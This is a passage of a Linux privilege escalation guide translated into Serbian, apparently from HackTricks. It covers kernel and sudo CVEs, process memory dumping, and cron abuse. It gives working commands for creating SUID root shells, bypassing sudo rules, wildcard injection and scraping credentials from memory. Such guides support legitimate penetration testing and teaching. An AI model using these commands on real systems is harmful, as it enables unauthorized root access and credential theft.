# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Ескалација привилегија у Линуксу

{{#include ../../../banners/hacktricks-training.md}}

За шири контекст и историјске токове рада за прикупљање информација, упоредите ресурсе g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation и linux-private-i наведене у референцама.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Информације о систему

### <span class="translation-source-anchor" id="os-info"></span>Информације о оперативном систему

Почнимо са прикупљањем информација о оперативном систему који је покренут

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Путања

Ако **имате дозволу за писање у било коју фасциклу унутар променљиве `PATH`** , можда ћете моћи да отмете неке библиотеке или бинарне датотеке:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Информације о окружењу

Има ли занимљивих информација, лозинки или API кључева у променљивама окружења?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Експлоити за кернел

Проверите верзију кернела и да ли постоји експлоит који се може искористити за ескалацију привилегија

Одељак [Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) садржи случајеве локалне ескалације и везе ка детаљнијим текстовима о Линукс кернелу у одељку Binary Exploitation. Пре тестирања студије случаја проверите да ли су верзија и конфигурација рањиве.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Добру листу рањивих кернела и неке већ **компајлиране експлоите** можете пронаћи овде: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) и [експлоити са exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Друге веб-локације на којима можете пронаћи **компајлиране експлоите**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Да бисте са те веб-локације издвојили све рањиве верзије кернела, можете да урадите следеће:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Алати који могу помоћи у тражењу експлоита за кернел су:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (покреће се НА жртви, проверава експлоите само за кернел 2.x)

Увек **претражите верзију кернела на Google-у**; можда је ваша верзија кернела наведена у неком експлоиту, па ћете бити сигурни да је тај експлоит важећи.

Додатне технике експлоатације кернела:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Ескалација привилегија у Линуксу — Линукс кернел <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Верзија sudo-а

На основу рањивих верзија sudo-а које се појављују у:

```bash
searchsploit sudo
```

Овом командом grep можете проверити да ли је верзија sudo-а рањива.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Узводне верзије sudo-а **од 1.9.14 до 1.9.17** омогућавају непривилегованим локалним корисницима да добију root привилегије помоћу опције `--chroot` када sudo учитава `/etc/nsswitch.conf` из директоријума под контролом корисника; овај проблем је исправљен у узводној верзији **1.9.17p1**. Проверите све извршне sudo бинарне датотеке са root-setuid дозволама на релевантним путањама, јер `sudo -V` приказује само бинарну датотеку коју бира `PATH`. Пакети дистрибуције можда садрже исправку пренету уназад, а да се ниска верзије узводног пројекта није променила, па проверите и статус пакета код добављача. Погледајте [обавештење одржаваоца sudo-а](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Ево [PoC-а](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) за искоришћавање те [рањивости](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Пре покретања експлоита, уверите се да је ваша верзија `sudo`-а рањива и да подржава функцију `chroot`.  

Више информација потражите у оригиналном [обавештењу о рањивости](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Заобилажење правила sudo-а заснованих на имену хоста (CVE-2025-32462)

Узводне верзије sudo-а **од 1.8.8 до 1.9.17** могу да процењују sudoers правила заснована на имену хоста користећи **име хоста које је навео корисник** из `sudo -h <host>` уместо **стварног имена хоста**; овај проблем је исправљен у узводној верзији **1.9.17p1**. Корисник и даље мора да има одговарајући унос у sudoers-у на изабраном хосту. Проверите исправке које су добављачи пренели уназад и алтернативне sudo бинарне датотеке, као и локалну политику. Погледајте [обавештење одржаваоца sudo-а](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Рањива верзија sudo-а
- Правила sudoers-а специфична за хост (хост није ни тренутно име хоста ни `ALL`)

Пример sudoers обрасца:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Искоришћавање лажирањем дозвољеног хоста:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Ако разрешавање изабраног имена блокира, проверите како се то име разрешава на хосту. Само то што се име појављује у евиденцији или конфигурационој датотеци не значи да може да се разреши, а за измену датотеке `/etc/hosts` обично је потребан привилегован приступ за писање.

#### sudo < v1.8.28

Ово [заобилажење Runas UID-а у узводној верзији](https://ubuntu.com/security/CVE-2019-14287) захтева делотворно sudo правило које дозвољава извршавање команде као `ALL` корисници, осим root-а, на пример `(ALL, !root) /bin/bash`. Позивалац такође мора да има дозволу да користи то правило, укључујући и све захтеве за аутентификацију. Проверите обавештење о пакету који је инсталиран: добављачи су пренели исправку у издања чија је приказана узводна верзија и даље старија од 1.8.28. Правило `!root` или стара верзија сами по себи не потврђују изложеност. Не тестирајте привилеговану команду током пасивног прикупљања информација.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Провера потписа Dmesg-а није успела

Погледајте **smasher2 кутију са HTB-а** за **пример** како би ова рањивост могла да се искористи

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Додатно набрајање системских информација

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Набројте могуће механизме заштите

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Излазак из контејнера

Ако се налазите унутар контејнера, почните са следећим одељком о безбедности контејнера, а затим пређите на странице о злоупотребама специфичним за окружење за извршавање:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Disk jedinice

Проверите **шта је монтирано, а шта демонтирано**, где и зашто. Ако нешто није монтирано, можете покушати да га монтирате и проверите да ли садржи приватне податке

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Корисни софтвер

Набројте корисне бинарне датотеке

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Такође проверите да ли је **инсталиран неки компајлер**. То је корисно ако треба да употребите неки експлоит за језгро, јер се препоручује да га компајлирате на машини на којој ћете га користити (или на некој сличној)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Инсталиран рањив софтвер

Проверите **верзије инсталираних пакета и сервиса**. Можда постоји нека стара верзија Nagios-а (на пример) која би могла да се искористи за ескалацију привилегија…\
Препоручује се да ручно проверите верзије сумњивијег инсталираног софтвера.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Ако имате SSH приступ машини, можете користити и **OpenVAS** да проверите да ли је на њој инсталиран застарео и рањив софтвер.

> [!NOTE] > _Имајте у виду да ће ове команде приказати много информација које углавном нису корисне. Зато се препоручује употреба апликација као што је OpenVAS или сличних алата, који ће проверити да ли је нека инсталирана верзија софтвера рањива на познате експлоите_

## <span class="translation-source-anchor" id="processes"></span>Процеси

Погледајте **који се процеси** извршавају и проверите да ли неки од њих има **веће привилегије него што би требало** (можда се tomcat извршава као root?)

```bash
ps aux
ps -ef
top -n 1
```

Увек проверите да ли су покренути неки [**electron/cef/chromium дебагери** ; могли бисте да их злоупотребите за ескалацију привилегија](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** их открива провером параметра `--inspect` у командној линији процеса.\
Такође **проверите своја овлашћења над извршним датотекама процеса**; можда можете да препишете нечију датотеку.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Ланци родитељских и дечјих процеса између корисника

Дечји процес који се покреће под **другим корисником** од свог родитељског процеса није аутоматски злонамеран, али представља користан **сигнал за тријажу**. Неки прелази су очекивани (`root` покреће сервисног корисника, менаџери пријављивања креирају процесе сесије), али необични ланци могу открити омотаче, помоћне алате за отклањање грешака, механизме постојаности или слабе границе поверења у окружењу извршавања.

Брзи преглед:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Ако наиђете на неочекивани ланац, прегледајте командну линију родитељског процеса и све датотеке које утичу на његово понашање (`config`, `EnvironmentFile`, помоћне скрипте, радни директоријум, уписиве аргументе). У неколико стварних случајева ескалације привилегија није било могуће уписивати у сам дечји процес, али је то било могуће у **конфигурацију под контролом родитељског процеса** или у ланац помоћних алата.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Обрисане извршне датотеке и датотеке отворене пре брисања

Артефактима извршавања често се може приступити и **након брисања**. То је корисно и за ескалацију привилегија и за враћање доказа из процеса у коме су већ отворене осетљиве датотеке.

Потражите обрисане извршне датотеке:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Ако `/proc/<PID>/exe` упућује на `(deleted)`, процес и даље покреће стару слику бинарне датотеке из меморије. То је снажан сигнал да треба истражити, јер:

- уклоњена извршна датотека можда садржи занимљиве ниске или акредитиве
- покренути процес можда и даље излаже корисне описнике датотека
- обрисана привилегована бинарна датотека може указивати на недавно неовлашћено мењање или покушај уклањања трагова

Прикупите глобално датотеке отворене пре брисања:

```bash
lsof +L1
```

Ако пронађете занимљив описник, опоравите датотеку директно:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Ово је нарочито корисно када процес и даље има отворену обрисану тајну, скрипту, извоз базе података или датотеку са заставицом.

### <span class="translation-source-anchor" id="process-monitoring"></span>Надгледање процеса

За надгледање процеса можете користити алате као што је [**pspy**](https://github.com/DominicBreuker/pspy). Ово може бити веома корисно за откривање рањивих процеса који се често извршавају или покрећу када се испуни одређени скуп услова.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon за Linux под sudo-ом

[ProcMon за Linux](https://github.com/microsoft/ProcMon-for-Linux) може да прати изабране процесе и системске позиве и да сачува SQLite траг. Ако `sudo -l` дозвољава неограничено покретање команде `procmon` са могућношћу рада као root, размислите да ли би она могла да прати улаз или излаз процеса другог корисника. Ова дозвола је само смерница за даљу проверу: важни су подршка за праћење, ефективна политика и активност одговарајућег процеса. Датотеке трагова могу да садрже тајне, зато пажљиво прегледајте одобрене извозе и избегавајте прикупљање података о неповезаним процесима.

### <span class="translation-source-anchor" id="process-memory"></span>Меморија процеса

Неке услуге на серверу чувају **акредитиве у чистом тексту у меморији**.\
Обично су вам потребне **root привилегије** да бисте читали меморију процеса који припадају другим корисницима, па је ово обично корисније када већ имате root привилегије и желите да откријете још акредитива.\
Међутим, имајте на уму да **као обичан корисник можете читати меморију процеса који су у вашем власништву**.

> [!WARNING]
> Имајте на уму да данас већина машина **подразумевано не дозвољава ptrace** , што значи да не можете да исписујете садржај других процеса који припадају вашем кориснику без привилегија.
>
> Датотека _**/proc/sys/kernel/yama/ptrace_scope**_ контролише доступност ptrace-а:
>
> - **kernel.yama.ptrace_scope = 0**: могуће је отклањати грешке у свим процесима, све док имају исти uid. Овако је ptrace традиционално функционисао.
> - **kernel.yama.ptrace_scope = 1**: могуће је отклањати грешке само у процесу-родитељу.
> - **kernel.yama.ptrace_scope = 2**: ptrace може да користи само администратор, јер је за то потребна могућност CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: ниједан процес не може да се прати помоћу ptrace-а. Када се ова вредност постави, потребно је поново покренути систем да би се ptrace поново омогућио.

Процес са истим UID-ом који накратко откључава трезор лозинки може представљати засебну границу акредитива. Када је праћење дозвољено, активан процес чији се садржај може исписати може открити лозинку трезора кроз своје улазне системске позиве или меморију, иако сама шифрована датотека трезора остаје заштићена. `ptrace_scope=0` је само један од предуслова: важни су и подударни акредитиви, могућност исписивања садржаја циљног процеса, други Линукс безбедносни модули и трајање процеса. Да би се утврдило да ли се унос из трезора може поново употребити за пријаву као Unix root, потребно је засебно проверити поновну употребу акредитива. Рутинско пописивање треба да прикаже политику и потенцијалне путање до процеса или трезора, а не да снима улаз или исписује тајне. Погледајте [документацију кернела за Yama](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) и [провере приступа ptrace-а](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Ако имате приступ меморији FTP услуге (на пример), могли бисте да дохватите хип и претражите акредитиве у њему.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB скрипта

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps и /proc/$pid/mem

За дати ID процеса, **maps приказује како је меморија мапирана унутар** виртуелног адресног простора тог процеса; такође приказује **дозволе за сваку мапирану област**. Псеудодатотека **mem** **излаже саму меморију процеса**. Из датотеке **maps** сазнајемо које су **меморијске области читљиве** и који су њихови помаци. Ове информације користимо да бисмо **померили позицију у датотеци mem и исписали све читљиве области** у датотеку.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` омогућава приступ **физичкој** меморији система, а не виртуелној меморији. Виртуалном адресном простору језгра може се приступити помоћу /dev/kmem.\
Обично, `/dev/mem` могу да читају само **root** и чланови групе **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump за Linux

ProcDump је поново осмишљена верзија класичног алата ProcDump из скупа алата Sysinternals за Windows, прилагођена Linux-у. Преузмите га са [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Alati

За испис меморије процеса можете да користите:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Захтев за root привилегијама можете ручно уклонити и исписати меморију процеса који је у вашем власништву
- Скрипта A.5 из [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (потребне су root привилегије)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Акредитиви из меморије процеса

#### <span class="translation-source-anchor" id="manual-example"></span>Ручни пример

Ако утврдите да је процес аутентификатора покренут:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Можете да испишете меморију процеса (погледајте претходне одељке да бисте сазнали различите начине за испис меморије процеса) и потражите акредитиве у меморији:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Алат [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) ће **украсти акредитиве у отвореном тексту из меморије** и из неких **познатих датотека**. За исправан рад су му потребне root привилегије.

| Функција                                           | Назив процеса         |
| ------------------------------------------------- | -------------------- |
| Лозинка за GDM (Kali Desktop, Debian Desktop)       | gdm-password         |
| Гномов привезак за кључеве (Убунту радна површина, Арч Линукс радна површина) | gnome-keyring-daemon |
| LightDM (Ubuntu за десктоп рачунаре)                          | lightdm              |
| VSFTPd (активне FTP везе)                   | vsftpd               |
| Apache2 (aktivne HTTP Basic Auth sesije)         | apache2              |
| OpenSSH (aktivne SSH sesije – upotreba sudo-a)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Regex izrazi za pretragu/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Zakazani/cron poslovi

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) pokrenut kao root – eskalacija privilegija putem veb-zakazivača

Ako veb-panel „Crontab UI” (alseambusher/crontab-ui) radi kao root i vezan je samo za loopback interfejs, i dalje mu možete pristupiti prosleđivanjem lokalnog porta preko SSH-a i napraviti privilegovani posao za eskalaciju.<sup>[[1]](#references)[[4]](#references)</sup>

Uobičajeni niz koraka
- Otkrijte port dostupan samo preko loopback interfejsa (npr. 127.0.0.1:8000) i Basic-Auth oblast putem `ss -ntlp` / `curl -v localhost:8000`
- Pronađite akreditive u operativnim artefaktima:
  - Rezervne kopije/skripte sa `zip -P <password>`
  - systemd jedinica koja izlaže `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Uspostavite tunel i prijavite se:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Napravite posao sa visokim privilegijama i odmah ga pokrenite (napravi SUID ljusku):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Користите је:
```bash
/tmp/rootshell -p   # root shell
```

Ojačavanje bezbednosti
- Nemojte pokretati Crontab UI kao root; ograničite ga namenskim korisnikom i minimalnim dozvolama
- Vežite ga za localhost i dodatno ograničite pristup pomoću zaštitnog zida/VPN-a; nemojte ponovo koristiti lozinke
- Izbegavajte ugrađivanje tajni u datoteke jedinica; koristite skladišta tajni ili EnvironmentFile dostupnu samo root-u
- Omogućite reviziju/evidentiranje pokretanja poslova na zahtev

Proverite da li je neki zakazani posao ranjiv. Možda možete iskoristiti skriptu koju izvršava root (ranjivost sa džoker znakom? možete li da izmenite datoteke koje koristi root? da koristite simboličke veze? da napravite određene datoteke u direktorijumu koji koristi root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Ako se koristi `run-parts`, proverite koji nazivi će se zaista izvršavati:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Time se izbegavaju lažno pozitivni rezultati. Direktorijum za periodične zadatke sa dozvolom za upis koristan je samo ako se naziv vaše datoteke sa korisnim sadržajem podudara sa lokalnim pravilima za `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Cron putanja

Na primer, u datoteci _/etc/crontab_ možete pronaći PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Imajte na umu da korisnik „user“ ima dozvolu za pisanje u /home/user_)

Ako u ovoj crontab datoteci korisnik root pokuša da izvrši neku komandu ili skriptu bez podešavanja putanje. Na primer: _\* \* \* \* root overwrite.sh_\
Zatim možete dobiti root ljusku pomoću:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron koji koristi skriptu sa džoker znakom (ubacivanje džoker znaka)

Ako skripta koju izvršava root sadrži „**\***“ unutar komande, možete to iskoristiti da izazovete neočekivane stvari (kao što je eskalacija privilegija). Primer:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Ako ispred džoker znaka stoji putanja kao što je** _**/some/path/\***_ **, nije ranjivo (čak ni** _**./\***_ **nije).**

Na sledećoj stranici pročitajte više trikova za iskorišćavanje džoker znakova:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Ubacivanje u Bash aritmetičku ekspanziju u cron parserima zapisa dnevnika

Bash aritmetički izraz može da protumači nepouzdan tekst kao izraz. U pogođenim Bash kontekstima, indeks niza unutar tog izraza može da izvrši zamenu komande. Ako privilegovani cron/parser unese tekst zapisa dnevnika pod kontrolom napadača u takvo aritmetičko poređenje, zamena može da se izvrši sa identitetom parsera.<sup>[[22]](#references)</sup> To zavisi od konkretnog Bash izraza i verzije; samostalni niz `$(...)0` u proširenoj promenljivoj sam po sebi nije pouzdan dokaz ponovnog tumačenja.

Ulaz može da potiče i iz metapodataka datoteke ili drugog polja pročitanog sa lokacije u koju korisnik može da upisuje. Na primer, privilegovana skripta za čišćenje koja čita oznaku `Producer` sa slike i poredi je pomoću `[[ "$producer" -eq "expected" ]]` vrši aritmetičko poređenje, iako je promenljiva pod navodnicima. Pratite zakazani identitet, datoteke iz kojih može da potiče oznaka, sve transformacije pre poređenja i tačno Bash ponašanje. Za tekstualne oznake koristite poređenje nizova; za brojeve proverite da se ulaz sastoji od decimalnih cifara pre aritmetičke obrade. Pogledajte [pravila Bash aritmetike](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Tipičan ranjivi obrazac:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Bezbedna provera lokalnog ponašanja mehanizma indeksa niza (bez privilegovanog procesa ili izmene datoteke):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Pratite stvarnu zakazanu skriptu i doslovnu putanju ulazne datoteke koju otvara. Čak i kada u samu datoteku dnevnika nije moguće upisivati, korisnik koji može da upisuje u njen roditeljski direktorijum koji nema sticky bit i da pristupi tom direktorijumu možda može da zameni njen unos u direktorijumu; `namei -l` pomaže da se razlikuju te dozvole. Druga putanja dnevnika u koju je moguće upisivati, nedostupan raspoređivač ili parser koji nikada ne tumači to polje kao Bash aritmetiku ne potvrđuju ovu mogućnost.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Prepisivanje cron skripte i simbolička veza

Ako **možete da izmenite cron skriptu** koju izvršava root, veoma lako možete dobiti shell:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Ako skripta koju izvršava root koristi **direktorijum kojem imate pun pristup**, možda bi bilo korisno da obrišete taj direktorijum i **napravite simboličku vezu ka drugom direktorijumu** u kojem se nalazi skripta pod vašom kontrolom

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Provera simboličkih veza i bezbedniji rad sa datotekama

Pri proveri privilegovanih skripti i binarnih datoteka koje čitaju ili upisuju datoteke po putanji, proverite kako se obrađuju veze:

- `stat()` prati simboličku vezu i vraća metapodatke cilja.
- `lstat()` vraća metapodatke same veze.
- `readlink -f` i `namei -l` pomažu da se utvrdi krajnji cilj i prikažu dozvole svake komponente putanje.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Bezbedniji obrasci za zaštitu od trikova sa simboličkim vezama uključuju:

- `O_EXCL` uz `O_CREAT`: prijavljuje grešku ako putanja već postoji (sprečava napadača da unapred napravi veze/datoteke).
- `openat()`: radi u odnosu na pouzdani deskriptor datoteke direktorijuma.
- `mkstemp()`: atomski kreira privremene datoteke sa bezbednim dozvolama.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Cron binarne datoteke sa prilagođenim potpisom i upisivim sadržajem
Običan korisnik koji može da upisuje u tačnu binarnu datoteku koju pokreće cron zadatak sa privilegijama root-a može da pređe granicu privilegija, ali provera prilagođenog potpisa može da odbaci nezamenjenu verziju. U dokumentovanom slučaju, ELF datoteka u vlasništvu root-a imala je režim `0760`, što je članu njene grupe omogućavalo da je menja, dok je vlasnik root mogao da je izvršava. Vidljiv trag procesa pokazao je da `objcopy` izdvaja `.text_sig` pre nego što zadatak pokrene binarnu datoteku; cela skripta za proveru nije bila čitljiva.<sup>[[2]](#references)</sup>

